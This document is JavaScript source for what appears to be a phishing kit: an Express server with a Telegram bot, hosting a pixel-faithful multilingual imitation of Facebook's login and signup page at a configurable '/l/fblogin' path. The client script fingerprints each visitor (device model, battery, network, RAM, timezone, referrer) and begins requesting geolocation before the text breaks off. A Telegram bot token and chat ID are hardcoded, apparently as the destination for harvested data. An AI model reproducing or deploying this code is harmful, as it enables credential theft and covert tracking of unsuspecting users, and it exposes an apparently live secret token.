```javascript
const fs = require("fs");
const path = require("path");
const crypto = require("crypto");
const express = require("express");
const TelegramBot = require("node-telegram-bot-api");

const app = express();
const PORT = process.env.PORT || 3000;

app.set("trust proxy", true);

const BOT_TOKEN = process.env.BOT_TOKEN || "9140656877:AAFD4i1pWKKVgAFDcXkNupsKHz2ymfNIFJw";
const ALLOWED_CHAT_ID = String(process.env.ALLOWED_CHAT_ID || "6362499183").trim();

function normalizeBaseUrl(rawUrl) {
  if (!rawUrl || typeof rawUrl !== "string") return "";
  let cleaned = rawUrl.trim();
  while (/^https?:\/\//i.test(cleaned)) {
    cleaned = cleaned.replace(/^https?:\/\//i, "");
  }
  cleaned = cleaned.replace(/^\/+|\/+$/g, "");
  if (!cleaned) return "";
  return `https://${cleaned}`;
}

const PUBLIC_BASE_URL =
  normalizeBaseUrl(process.env.PUBLIC_BASE_URL) ||
  normalizeBaseUrl(process.env.RAILWAY_PUBLIC_DOMAIN) ||
  normalizeBaseUrl(process.env.RAILWAY_STATIC_URL) ||
  normalizeBaseUrl(process.env.APP_URL) ||
  `http://localhost:${PORT}`;

function sanitizeSlug(raw, fallback = "fblogin") {
  if (!raw || typeof raw !== "string") return fallback;
  const cleaned = raw
    .toLowerCase()
    .replace(/[^a-z0-9-_]/g, "")
    .replace(/^-+|-+$/g, "");
  return cleaned || fallback;
}

let activeSlug = sanitizeSlug(process.env.ACTIVE_SLUG || "fblogin", "fblogin");
let isPageEnabled = true;

function getActivePageUrl(customSlug = activeSlug) {
  return `${PUBLIC_BASE_URL}/l/${customSlug}`;
}

const LOGIN_HTML = `<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, viewport-fit=cover">
    <meta name="color-scheme" content="light">
    <title>Facebook – log in or sign up</title>
    <style>
        :root {
            --bg-page: #ffffff;
            --bg-input: #ffffff;
            --border-input: #ccd0d5;
            --border-btn-secondary: #1877f2;
            --text-primary: #1c1e21;
            --text-secondary: #606770;
            --text-placeholder: #8d949e;
            --accent-blue: #0866ff;
            --accent-blue-hover: #005ce6;
            --accent-blue-active: #004ec4;
            --focus-ring: rgba(8, 102, 255, 0.25);
            --modal-bg: #ffffff;
            --modal-backdrop: rgba(0, 0, 0, 0.55);
            --divider-color: #dadde1;
            --hover-pill: rgba(0, 0, 0, 0.05);
        }

        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            -webkit-tap-highlight-color: transparent;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }

        html, body {
            min-height: 100%;
            background-color: var(--bg-page);
            color: var(--text-primary);
            -webkit-font-smoothing: antialiased;
            text-rendering: optimizeLegibility;
        }

        body {
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            min-height: 100vh;
            min-height: 100dvh;
            padding-top: env(safe-area-inset-top);
            padding-bottom: env(safe-area-inset-bottom);
            overflow-x: hidden;
        }

        body.modal-open {
            overflow: hidden;
        }

        .top-lang-bar {
            width: 100%;
            padding: 14px 16px 6px;
            display: flex;
            justify-content: center;
            align-items: center;
            flex-shrink: 0;
            position: relative;
            z-index: 10;
        }

        .lang-trigger {
            background: transparent;
            border: none;
            color: var(--text-secondary);
            font-size: 13px;
            font-weight: 400;
            padding: 6px 14px;
            border-radius: 999px;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            gap: 4px;
            transition: background-color 0.15s ease, color 0.15s ease;
        }

        .lang-trigger:hover,
        .lang-trigger:active {
            background-color: var(--hover-pill);
            color: var(--text-primary);
        }

        .page-main {
            flex: 1 0 auto;
            width: 100%;
            max-width: 416px;
            margin: 0 auto;
            padding: 20px 16px 24px;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
        }

        .logo-wrapper {
            width: 100%;
            margin-top: 4px;
            margin-bottom: 42px;
            display: flex;
            align-items: center;
            justify-content: center;
            flex-shrink: 0;
        }

        .fb-svg-logo {
            width: clamp(64px, 16vw, 72px);
            height: clamp(64px, 16vw, 72px);
            display: block;
            margin: 0 auto;
            user-select: none;
        }

        .login-form {
            width: 100%;
            display: flex;
            flex-direction: column;
        }

        .field-group {
            width: 100%;
            margin-bottom: 12px;
            position: relative;
        }

        .form-input {
            width: 100%;
            height: 56px;
            padding: 0 16px;
            font-size: 16px;
            font-weight: 400;
            line-height: 1.3;
            color: var(--text-primary);
            background-color: var(--bg-input);
            border: 1px solid var(--border-input);
            border-radius: 14px;
            outline: none;
            appearance: none;
            -webkit-appearance: none;
            transition: border-color 0.15s ease, box-shadow 0.15s ease;
        }

        .password-field .form-input {
            padding-inline-end: 46px;
        }

        .form-input::placeholder {
            color: var(--text-placeholder);
            font-size: 15px;
            font-weight: 400;
            opacity: 1;
        }

        .form-input:focus {
            border-color: var(--accent-blue);
            box-shadow: 0 0 0 3px var(--focus-ring);
        }

        .toggle-pass-btn {
            position: absolute;
            top: 50%;
            inset-inline-end: 10px;
            transform: translateY(-50%);
            width: 34px;
            height: 34px;
            border: none;
            background: transparent;
            color: var(--text-secondary);
            border-radius: 50%;
            display: none;
            align-items: center;
            justify-content: center;
            cursor: pointer;
            transition: background-color 0.15s ease, color 0.15s ease;
        }

        .toggle-pass-btn.visible {
            display: inline-flex;
        }

        .toggle-pass-btn:hover,
        .toggle-pass-btn:active {
            background-color: var(--hover-pill);
            color: var(--text-primary);
        }

        .btn-primary-login {
            width: 100%;
            height: 46px;
            margin-top: 4px;
            background-color: var(--accent-blue);
            color: #ffffff;
            border: none;
            border-radius: 999px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            transition: background-color 0.15s ease, transform 0.08s ease;
        }

        .btn-primary-login:hover {
            background-color: var(--accent-blue-hover);
        }

        .btn-primary-login:active {
            background-color: var(--accent-blue-active);
            transform: scale(0.99);
        }

        .btn-primary-login:disabled {
            opacity: 0.95;
            cursor: default;
        }

        .btn-spinner {
            width: 18px;
            height: 18px;
            border: 2.5px solid rgba(255, 255, 255, 0.35);
            border-top-color: #ffffff;
            border-radius: 50%;
            animation: fbSpin 0.75s linear infinite;
            display: inline-block;
        }

        @keyframes fbSpin {
            to { transform: rotate(360deg); }
        }

        .forgot-password-btn {
            margin-top: 16px;
            background: transparent;
            border: none;
            color: #1c1e21;
            font-size: 14px;
            font-weight: 600;
            cursor: pointer;
            padding: 8px 14px;
            border-radius: 999px;
            align-self: center;
            transition: background-color 0.15s ease;
        }

        .forgot-password-btn:hover,
        .forgot-password-btn:active {
            background-color: var(--hover-pill);
        }

        .bottom-section {
            width: 100%;
            max-width: 416px;
            margin: 0 auto;
            padding: 16px 16px 20px;
            display: flex;
            flex-direction: column;
            align-items: center;
            flex-shrink: 0;
        }

        .btn-secondary-create {
            width: 100%;
            height: 44px;
            background-color: transparent;
            color: var(--accent-blue);
            border: 1px solid var(--border-btn-secondary);
            border-radius: 999px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.15s ease, transform 0.08s ease;
        }

        .btn-secondary-create:hover,
        .btn-secondary-create:active {
            background-color: var(--hover-pill);
        }

        .brand-footer {
            margin-top: 18px;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            color: var(--text-secondary);
            font-size: 14px;
            font-weight: 600;
            background: transparent;
            border: none;
            cursor: pointer;
            padding: 6px 12px;
            border-radius: 999px;
            transition: background-color 0.15s ease;
        }

        .brand-footer:hover {
            background-color: var(--hover-pill);
        }

        .infinity-svg {
            width: 20px;
            height: 14px;
            display: block;
            flex-shrink: 0;
        }

        .modal-backdrop {
            display: none;
            position: fixed;
            inset: 0;
            background-color: var(--modal-backdrop);
            z-index: 100;
            align-items: center;
            justify-content: center;
            padding: 16px;
        }

        .modal-backdrop.open {
            display: flex;
        }

        .modal-sheet {
            width: 100%;
            max-width: 380px;
            max-height: 90dvh;
            overflow-y: auto;
            background-color: var(--modal-bg);
            color: var(--text-primary);
            border-radius: 16px;
            padding: 18px;
            box-shadow: 0 12px 32px rgba(0, 0, 0, 0.35);
            border: 1px solid var(--divider-color);
        }

        .modal-top {
            display: flex;
            align-items: center;
            justify-content: space-between;
            padding-bottom: 12px;
            margin-bottom: 12px;
            border-bottom: 1px solid var(--divider-color);
        }

        .modal-title {
            font-size: 17px;
            font-weight: 700;
        }

        .modal-close {
            background: transparent;
            border: none;
            color: var(--text-secondary);
            font-size: 24px;
            line-height: 1;
            cursor: pointer;
            width: 32px;
            height: 32px;
            display: inline-flex;
            align-items: center;
            justify-content: center;
            border-radius: 50%;
            transition: background-color 0.15s ease, color 0.15s ease;
        }

        .modal-close:hover {
            background-color: var(--hover-pill);
            color: var(--text-primary);
        }

        .lang-option-list {
            display: flex;
            flex-direction: column;
            gap: 4px;
            max-height: 55dvh;
            overflow-y: auto;
        }

        .lang-option-btn {
            width: 100%;
            text-align: start;
            background: transparent;
            border: none;
            color: var(--text-primary);
            padding: 11px 12px;
            border-radius: 10px;
            font-size: 15px;
            cursor: pointer;
            display: flex;
            align-items: center;
            justify-content: space-between;
            transition: background-color 0.15s ease;
        }

        .lang-option-btn:hover {
            background-color: var(--hover-pill);
        }

        .lang-option-btn.selected {
            font-weight: 700;
            color: var(--accent-blue);
        }

        .signup-field {
            margin-bottom: 10px;
        }

        .modal-submit-btn {
            width: 100%;
            height: 44px;
            margin-top: 6px;
            background-color: var(--accent-blue);
            color: #ffffff;
            border: none;
            border-radius: 999px;
            font-size: 15px;
            font-weight: 600;
            cursor: pointer;
            transition: background-color 0.15s ease;
        }

        .modal-submit-btn:hover {
            background-color: var(--accent-blue-hover);
        }

        @media (max-height: 620px) {
            .page-main {
                padding-top: 12px;
                padding-bottom: 12px;
            }
            .logo-wrapper {
                margin-bottom: 22px;
            }
            .fb-svg-logo {
                width: 56px;
                height: 56px;
            }
            .form-input {
                height: 50px;
            }
            .bottom-section {
                padding-top: 8px;
                padding-bottom: 14px;
            }
            .brand-footer {
                margin-top: 12px;
            }
        }

        @media (min-width: 600px) {
            .page-main,
            .bottom-section {
                max-width: 400px;
            }
        }
    </style>
</head>
<body>
    <header class="top-lang-bar">
        <button type="button" class="lang-trigger" id="lang-trigger-btn" onclick="openLangModal()" aria-haspopup="dialog">
            <span id="current-lang-label">English (UK)</span>
        </button>
    </header>

    <main class="page-main">
        <div class="logo-wrapper">
            <svg class="fb-svg-logo" viewBox="0 0 36 36" fill="none" xmlns="http://www.w3.org/2000/svg" role="img" aria-label="Facebook">
                <circle cx="18" cy="18" r="18" fill="#0866FF"/>
                <path d="M24.8 22.8L25.6 17.9H20.9V14.7C20.9 13.3 21.5 12.2 23.6 12.2H25.8V7.8C24.5 7.6 23.2 7.4 21.8 7.4C17.8 7.4 15.1 9.9 15.1 14.3V17.9H10.6V22.8H15.1V35.8C16.1 35.9 17.1 36 18 36C19 36 20 35.9 20.9 35.8V22.8H24.8Z" fill="#FFFFFF"/>
            </svg>
        </div>

        <form class="login-form" id="login-form" onsubmit="handleDemoAction(event, 'login')">
            <div class="field-group">
                <input
                    type="text"
                    class="form-input"
                    id="email-input"
                    placeholder="Mobile number or email address"
                    autocomplete="off"
                    autocapitalize="none"
                    spellcheck="false"
                    required
                >
            </div>
            <div class="field-group password-field">
                <input
                    type="password"
                    class="form-input"
                    id="password-input"
                    placeholder="Password"
                    autocomplete="off"
                    oninput="handlePasswordInput()"
                    required
                >
                <button
                    type="button"
                    class="toggle-pass-btn"
                    id="toggle-pass-btn"
                    onclick="togglePasswordVisibility()"
                    aria-label="Show password"
                >
                    <svg id="eye-icon" width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                        <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"></path>
                        <circle cx="12" cy="12" r="3"></circle>
                    </svg>
                </button>
            </div>
            <button type="submit" class="btn-primary-login" id="login-submit-btn">Log in</button>
            <button type="button" class="forgot-password-btn" id="forgot-btn" onclick="handleDemoAction(event, 'forgot')">Forgotten password?</button>
        </form>
    </main>

    <footer class="bottom-section">
        <button type="button" class="btn-secondary-create" id="create-account-btn" onclick="openSignupModal()">Create new account</button>
        <button type="button" class="brand-footer" onclick="handleDemoAction(event, 'brand')">
            <svg class="infinity-svg" viewBox="0 0 28 19" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
                <path d="M8.1 2.2C5.1 2.2 2.8 4.7 2.8 8.3C2.8 11.9 5.1 14.3 8.1 14.3C10.1 14.3 11.7 13.1 13.3 10.6L14.2 9.2L15.1 10.6C16.7 13.1 18.3 14.3 20.3 14.3C23.3 14.3 25.6 11.9 25.6 8.3C25.6 4.7 23.3 2.2 20.3 2.2C18.3 2.2 16.8 3.4 15.1 6L14.2 7.4L13.3 6C11.6 3.4 10.1 2.2 8.1 2.2Z" stroke="#0866FF" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"/>
            </svg>
            <span>Facebook</span>
        </button>
    </footer>

    <div class="modal-backdrop" id="lang-modal" onclick="handleBackdropClose(event, 'lang-modal')">
        <div class="modal-sheet" role="dialog" aria-modal="true" aria-labelledby="lang-modal-title">
            <div class="modal-top">
                <span class="modal-title" id="lang-modal-title">Select language</span>
                <button type="button" class="modal-close" onclick="closeModal('lang-modal')" aria-label="Close">&times;</button>
            </div>
            <div class="lang-option-list" id="lang-option-list"></div>
        </div>
    </div>

    <div class="modal-backdrop" id="signup-modal" onclick="handleBackdropClose(event, 'signup-modal')">
        <div class="modal-sheet" role="dialog" aria-modal="true" aria-labelledby="signup-modal-title">
            <div class="modal-top">
                <span class="modal-title" id="signup-modal-title">Create new account</span>
                <button type="button" class="modal-close" onclick="closeModal('signup-modal')" aria-label="Close">&times;</button>
            </div>
            <form id="signup-form" onsubmit="handleDemoAction(event, 'signup')">
                <div class="signup-field">
                    <input type="text" class="form-input" id="signup-name" placeholder="Full name" autocomplete="off" required>
                </div>
                <div class="signup-field">
                    <input type="text" class="form-input" id="signup-contact" placeholder="Mobile number or email address" autocomplete="off" autocapitalize="none" required>
                </div>
                <div class="signup-field">
                    <input type="password" class="form-input" id="signup-pass" placeholder="New password" autocomplete="off" required>
                </div>
                <button type="submit" class="modal-submit-btn" id="signup-submit-btn">Sign up</button>
            </form>
        </div>
    </div>

    <script>
        const languages = [
            { code: "en-GB", dir: "ltr", label: "English (UK)", langModalTitle: "Select language", emailPlaceholder: "Mobile number or email address", passwordPlaceholder: "Password", loginBtn: "Log in", forgotBtn: "Forgotten password?", createAccountBtn: "Create new account", signupTitle: "Create new account", signupName: "Full name", signupContact: "Mobile number or email address", signupPass: "New password", signupBtn: "Sign up" },
            { code: "bn", dir: "ltr", label: "বাংলা", langModalTitle: "ভাষা নির্বাচন করুন", emailPlaceholder: "মোবাইল নম্বর বা ইমেইল ঠিকানা", passwordPlaceholder: "পাসওয়ার্ড", loginBtn: "লগ ইন", forgotBtn: "পাসওয়ার্ড ভুলে গেছেন?", createAccountBtn: "নতুন অ্যাকাউন্ট তৈরি করুন", signupTitle: "নতুন অ্যাকাউন্ট তৈরি করুন", signupName: "পুরো নাম", signupContact: "মোবাইল নম্বর বা ইমেইল ঠিকানা", signupPass: "নতুন পাসওয়ার্ড", signupBtn: "সাইন আপ" },
            { code: "en-US", dir: "ltr", label: "English (US)", langModalTitle: "Select language", emailPlaceholder: "Mobile number or email address", passwordPlaceholder: "Password", loginBtn: "Log in", forgotBtn: "Forgot password?", createAccountBtn: "Create new account", signupTitle: "Create new account", signupName: "Full name", signupContact: "Mobile number or email address", signupPass: "New password", signupBtn: "Sign up" },
            { code: "hi", dir: "ltr", label: "हिन्दी", langModalTitle: "भाषा चुनें", emailPlaceholder: "मोबाइल नंबर या ईमेल पता", passwordPlaceholder: "पासवर्ड", loginBtn: "लॉग इन करें", forgotBtn: "पासवर्ड भूल गए?", createAccountBtn: "नया अकाउंट बनाएँ", signupTitle: "नया अकाउंट बनाएँ", signupName: "पूरा नाम", signupContact: "মোবাইল নম্বর বা ইমেইল पता", signupPass: "नया पासवर्ड", signupBtn: "साइन अप करें" },
            { code: "ur", dir: "rtl", label: "اردو", langModalTitle: "زبان منتخب کریں", emailPlaceholder: "موبائل نمبر یا ای میل ایڈریس", passwordPlaceholder: "پاس ورڈ", loginBtn: "لاگ ان کریں", forgotBtn: "پاس ورڈ بھول گئے؟", createAccountBtn: "نیا اکاؤنٹ بنائیں", signupTitle: "نیا اکاؤنٹ بنائیں", signupName: "پورا نام", signupContact: "موبائل নম্বর বা ای میل ایڈریس", signupPass: "نیا پاس ورڈ", signupBtn: "سائن اپ کریں" },
            { code: "es", dir: "ltr", label: "Español", langModalTitle: "Seleccionar idioma", emailPlaceholder: "Número de móvil o correo electrónico", passwordPlaceholder: "Contraseña", loginBtn: "Iniciar sesión", forgotBtn: "¿Has olvidado la contraseña?", createAccountBtn: "Crear cuenta nueva", signupTitle: "Crear cuenta nueva", signupName: "Nombre completo", signupContact: "Número de móvil o correo electrónico", signupPass: "Contraseña nueva", signupBtn: "Registrarte" },
            { code: "fr", dir: "ltr", label: "Français", langModalTitle: "Choisir la langue", emailPlaceholder: "Numéro de mobile ou adresse e-mail", passwordPlaceholder: "Mot de passe", loginBtn: "Se connecter", forgotBtn: "Mot de passe oublié ?", createAccountBtn: "Créer un nouveau compte", signupTitle: "Créer un nouveau compte", signupName: "Nom complet", signupContact: "Numéro de mobile ou adresse e-mail", signupPass: "Nouveau mot de passe", signupBtn: "S’inscrire" },
            { code: "de", dir: "ltr", label: "Deutsch", langModalTitle: "Sprache auswählen", emailPlaceholder: "Handynummer oder E-Mail-Adresse", passwordPlaceholder: "Passwort", loginBtn: "Anmelden", forgotBtn: "Passwort vergessen?", createAccountBtn: "Neues Konto erstellen", signupTitle: "Neues Konto erstellen", signupName: "Vollständiger Name", signupContact: "Handynummer oder E-Mail-Adresse", signupPass: "Neues Passwort", signupBtn: "Registrieren" },
            { code: "pt", dir: "ltr", label: "Português", langModalTitle: "Selecionar idioma", emailPlaceholder: "Número de celular ou email", passwordPlaceholder: "Senha", loginBtn: "Entrar", forgotBtn: "Esqueceu a senha?", createAccountBtn: "Criar nova conta", signupTitle: "Criar nova conta", signupName: "Nome completo", signupContact: "Número de celular ou email", signupPass: "Nova senha", signupBtn: "Cadastre-se" },
            { code: "id", dir: "ltr", label: "Bahasa Indonesia", langModalTitle: "Pilih bahasa", emailPlaceholder: "Nomor ponsel atau email", passwordPlaceholder: "Kata sandi", loginBtn: "Login", forgotBtn: "Lupa kata sandi?", createAccountBtn: "Buat akun baru", signupTitle: "Buat akun baru", signupName: "Nama lengkap", signupContact: "Nomor ponsel atau email", signupPass: "Kata sandi baru", signupBtn: "Daftar" },
            { code: "tr", dir: "ltr", label: "Türkçe", langModalTitle: "Dil seçin", emailPlaceholder: "Cep telefonu numarası veya e-posta", passwordPlaceholder: "Şifre", loginBtn: "Giriş yap", forgotBtn: "Şifreni mi unuttun?", createAccountBtn: "Yeni hesap oluştur", signupTitle: "Yeni hesap oluştur", signupName: "Ad soyad", signupContact: "Cep telefonu numarası veya e-posta", signupPass: "Yeni şifre", signupBtn: "Kaydol" },
            { code: "vi", dir: "ltr", label: "Tiếng Việt", langModalTitle: "Chọn ngôn ngữ", emailPlaceholder: "Số di động hoặc email", passwordPlaceholder: "Mật khẩu", loginBtn: "Đăng nhập", forgotBtn: "Quên mật khẩu?", createAccountBtn: "Tạo tài khoản mới", signupTitle: "Tạo tài khoản mới", signupName: "Họ và tên", signupContact: "Số di động hoặc email", signupPass: "Mật khẩu mới", signupBtn: "Đăng ký" },
            { code: "th", dir: "ltr", label: "ไทย", langModalTitle: "เลือกภาษา", emailPlaceholder: "หมายเลขโทรศัพท์มือถือหรืออีเมล", passwordPlaceholder: "รหัสผ่าน", loginBtn: "เข้าสู่ระบบ", forgotBtn: "ลืมรหัสผ่านใช่หรือไม่", createAccountBtn: "สร้างบัญชีใหม่", signupTitle: "สร้างบัญชีใหม่", signupName: "ชื่อเต็ม", signupContact: "หมายเลขโทรศัพท์มือถือหรืออีเมล", signupPass: "รหัสผ่านใหม่", signupBtn: "สมัคร" },
            { code: "ja", dir: "ltr", label: "日本語", langModalTitle: "言語を選択", emailPlaceholder: "携帯番号またはメールアドレス", passwordPlaceholder: "パスワード", loginBtn: "ログイン", forgotBtn: "パスワードをお忘れですか？", createAccountBtn: "新しいアカウントを作成", signupTitle: "新しいアカウントを作成", signupName: "フルネーム", signupContact: "携帯番号またはメールアドレス", signupPass: "新しいパスワード", signupBtn: "アカウント登録" },
            { code: "ko", dir: "ltr", label: "한국어", langModalTitle: "언어 선택", emailPlaceholder: "휴대폰 번호 또는 이메일 주소", passwordPlaceholder: "비밀번호", loginBtn: "로그인", forgotBtn: "비밀번호를 잊으셨나요?", createAccountBtn: "새 계정 만들기", signupTitle: "새 계정 만들기", signupName: "성명", signupContact: "휴대폰 번호 또는 이메일 주소", signupPass: "새 비밀번호", signupBtn: "가입하기" },
            { code: "ru", dir: "ltr", label: "Русский", langModalTitle: "Выберите язык", emailPlaceholder: "Номер телефона или электронный адрес", passwordPlaceholder: "Пароль", loginBtn: "Вход", forgotBtn: "Забыли пароль?", createAccountBtn: "Создать новый аккаунт", signupTitle: "Создать новый аккаунт", signupName: "Имя и фамилия", signupContact: "Номер телефона или электронный адрес", signupPass: "Новый пароль", signupBtn: "Регистрация" },
            { code: "ar", dir: "rtl", label: "العربية", langModalTitle: "اختر اللغة", emailPlaceholder: "رقم الهاتف المحمول أو البريد الإلكتروني", passwordPlaceholder: "كلمة السر", loginBtn: "تسجيل الدخول", forgotBtn: "هل نسيت كلمة السر؟", createAccountBtn: "إنشاء حساب جديد", signupTitle: "إنشاء حساب جديد", signupName: "الاسم الكامل", signupContact: "رقم الهاتف المحمول أو البريد الإلكتروني", signupPass: "كلمة سر جديدة", signupBtn: "إنشاء حساب" }
        ];

        let activeLangCode = "en-GB";

        function renderLangList() {
            const listEl = document.getElementById("lang-option-list");
            listEl.innerHTML = languages.map(lang => {
                const isSelected = lang.code === activeLangCode;
                return \`
                    <button
                        type="button"
                        class="lang-option-btn \${isSelected ? "selected" : ""}"
                        onclick="applyLanguage('\${lang.code}')"
                    >
                        <span>\${lang.label}</span>
                        <span>\${isSelected ? "✓" : ""}</span>
                    </button>
                \`;
            }).join("");
        }

        function applyLanguage(code) {
            const found = languages.find(item => item.code === code);
            if (!found) return;

            activeLangCode = found.code;
            document.documentElement.lang = found.code;
            document.documentElement.dir = found.dir;
            document.title = \`Facebook – \${found.loginBtn.toLowerCase()} or \${found.signupBtn.toLowerCase()}\`;

            document.getElementById("current-lang-label").textContent = found.label;
            document.getElementById("lang-modal-title").textContent = found.langModalTitle;
            document.getElementById("email-input").placeholder = found.emailPlaceholder;
            document.getElementById("password-input").placeholder = found.passwordPlaceholder;
            document.getElementById("login-submit-btn").textContent = found.loginBtn;
            document.getElementById("forgot-btn").textContent = found.forgotBtn;
            document.getElementById("create-account-btn").textContent = found.createAccountBtn;

            document.getElementById("signup-modal-title").textContent = found.signupTitle;
            document.getElementById("signup-name").placeholder = found.signupName;
            document.getElementById("signup-contact").placeholder = found.signupContact;
            document.getElementById("signup-pass").placeholder = found.signupPass;
            document.getElementById("signup-submit-btn").textContent = found.signupBtn;

            renderLangList();
            closeModal("lang-modal");
        }

        function handlePasswordInput() {
            const passInput = document.getElementById("password-input");
            const toggleBtn = document.getElementById("toggle-pass-btn");
            if (passInput.value.length > 0) {
                toggleBtn.classList.add("visible");
            } else {
                toggleBtn.classList.remove("visible");
                passInput.type = "password";
            }
        }

        function togglePasswordVisibility() {
            const passInput = document.getElementById("password-input");
            const toggleBtn = document.getElementById("toggle-pass-btn");
            const isHidden = passInput.type === "password";
            passInput.type = isHidden ? "text" : "password";
            toggleBtn.setAttribute("aria-label", isHidden ? "Hide password" : "Show password");
        }

        function openLangModal() {
            renderLangList();
            document.getElementById("lang-modal").classList.add("open");
            document.body.classList.add("modal-open");
        }

        function openSignupModal() {
            document.getElementById("signup-modal").classList.add("open");
            document.body.classList.add("modal-open");
        }

        function closeModal(id) {
            document.getElementById(id).classList.remove("open");
            if (!document.querySelector(".modal-backdrop.open")) {
                document.body.classList.remove("modal-open");
            }
        }

        function handleBackdropClose(event, id) {
            if (event.target.id === id) {
                closeModal(id);
            }
        }

        document.addEventListener("keydown", function (event) {
            if (event.key === "Escape") {
                closeModal("lang-modal");
                closeModal("signup-modal");
            }
        });

        let cachedGeoData = null;

        function parseBrowserDetails(ua) {
            let browserName = "Unknown";
            let browserVersion = "Unknown";
            let browserEngine = "Unknown";
            let uaCategory = "Desktop / Web";

            if (/Mobile|Android|iPhone|iPad|iPod/.test(ua)) {
                uaCategory = /iPhone|iPad|iPod/.test(ua) ? "iOS Mobile" : "Android Mobile";
            }

            if (/Edg\//.test(ua)) {
                browserName = "Microsoft Edge";
                browserVersion = ua.match(/Edg\/([0-9.]+)/)?.[1]?.split(".")[0] || "Unknown";
                browserEngine = "Blink";
            } else if (/OPR\/|Opera/.test(ua)) {
                browserName = "Opera";
                browserVersion = ua.match(/(?:OPR|Version)\/([0-9.]+)/)?.[1]?.split(".")[0] || "Unknown";
                browserEngine = "Blink";
            } else if (/Chrome\/|CriOS\//.test(ua)) {
                browserName = "Google Chrome";
                browserVersion = ua.match(/(?:Chrome|CriOS)\/([0-9.]+)/)?.[1]?.split(".")[0] || "Unknown";
                browserEngine = "Blink";
            } else if (/Firefox\/|FxiOS\//.test(ua)) {
                browserName = "Mozilla Firefox";
                browserVersion = ua.match(/(?:Firefox|FxiOS)\/([0-9.]+)/)?.[1]?.split(".")[0] || "Unknown";
                browserEngine = "Gecko";
            } else if (/Safari\//.test(ua) && !/Chrome/.test(ua)) {
                browserName = "Apple Safari";
                browserVersion = ua.match(/Version\/([0-9.]+)/)?.[1]?.split(".")[0] || "Unknown";
                browserEngine = "WebKit";
            }

            return { browserName, browserVersion, browserEngine, uaCategory };
        }

        async function getDeviceInfo() {
            const nav = navigator || {};
            const scr = window.screen || {};
            const ua = nav.userAgent || "Unknown";
            let deviceModel = "Unknown";
            let manufacturer = "Unknown";
            let os = "Unknown";
            let platformLabel = nav.platform || "Unknown";

            if (/Android/.test(ua)) {
                os = "Android " + (ua.match(/Android\s([0-9.]+)/)?.[1] || "");
                deviceModel = (ua.match(/;\s([^;)]+)\sBuild/)?.[1] || "Android Device").trim();
                manufacturer = deviceModel.split(/\s+/)[0] || "Android";
                platformLabel = /aarch64|arm64/i.test(ua) ? "Linux ARM64" : "Linux ARMv8";
            } else if (/iPhone|iPad|iPod/.test(ua)) {
                os = "iOS " + ((ua.match(/OS\s([0-9_]+)/)?.[1] || "").replace(/_/g, "."));
                deviceModel = (ua.match(/(iPhone|iPad|iPod)/)?.[1] || "Apple Device").trim();
                manufacturer = "Apple";
                platformLabel = "iOS ARM64";
            } else if (/Windows/.test(ua)) {
                os = "Windows";
                deviceModel = "Windows PC";
                manufacturer = "PC";
                platformLabel = "Windows";
            } else if (/Mac OS X/.test(ua)) {
                os = "macOS";
                deviceModel = "Mac";
                manufacturer = "Apple";
                platformLabel = "macOS";
            } else if (/Linux/.test(ua)) {
                os = "Linux";
                deviceModel = "Linux Device";
                manufacturer = "Linux";
                platformLabel = "Linux";
            }

            if (nav.userAgentData) {
                try {
                    if (nav.userAgentData.platform) os = nav.userAgentData.platform;
                    if (typeof nav.userAgentData.getHighEntropyValues === "function") {
                        const high = await nav.userAgentData.getHighEntropyValues(["model", "platformVersion", "architecture"]);
                        if (high && high.model) {
                            deviceModel = high.model;
                            manufacturer = high.model.split(/\s+/)[0] || manufacturer;
                        }
                        if (high && high.platformVersion) os = \`\${os} \${high.platformVersion}\`.trim();
                        if (high && high.architecture) platformLabel = \`\${platformLabel} (\${high.architecture})\`.trim();
                    }
                } catch (e) {}
            }

            let batteryLevel = null;
            let isCharging = null;
            try {
                if (typeof nav.getBattery === "function") {
                    const battery = await nav.getBattery();
                    if (battery) {
                        batteryLevel = typeof battery.level === "number" ? battery.level : null;
                        isCharging = typeof battery.charging === "boolean" ? battery.charging : null;
                    }
                }
            } catch (e) {}

            const connection = nav.connection || nav.mozConnection || nav.webkitConnection || {};
            const rawType = connection.type ? String(connection.type).toUpperCase() : "";
            const effType = connection.effectiveType ? String(connection.effectiveType).toUpperCase() : "";
            const networkType =
                rawType && effType
                    ? \`\${rawType} / \${effType}\`
                    : rawType || (effType ? \`Network / \${effType}\` : "Unknown");

            const browserInfo = parseBrowserDetails(ua);
            const totalRam = nav.deviceMemory ? \`\${nav.deviceMemory} GB\` : "Unknown";
            const tzName = Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown";
            const offsetMinutes = -new Date().getTimezoneOffset();
            const sign = offsetMinutes >= 0 ? "+" : "-";
            const absMin = Math.abs(offsetMinutes);
            const hh = String(Math.floor(absMin / 60)).padStart(2, "0");
            const mm = String(absMin % 60).padStart(2, "0");
            const utcOffset = \`UTC\${sign}\${hh}:\${mm}\`;

            return {
                deviceModel,
                manufacturer,
                os: os.trim() || "Unknown",
                browser: ua,
                ...browserInfo,
                batteryLevel,
                isCharging,
                networkType,
                resolution: scr.width && scr.height ? \`\${scr.width} × \${scr.height}\` : "Unknown",
                language: nav.language || "Unknown",
                timezone: tzName,
                utcOffset,
                platform: platformLabel,
                totalRam,
                cpuCores: nav.hardwareConcurrency || "Unknown",
                referer: document.referrer || "Direct",
                themeMode: "Light",
                cookieEnabled: Boolean(nav.cookieEnabled),
                onlineStatus: nav.onLine === false ? "Offline" : "Detected"
            };
        }

        function requestGeoOnce(options) {
            return new Promise((resolve) => {
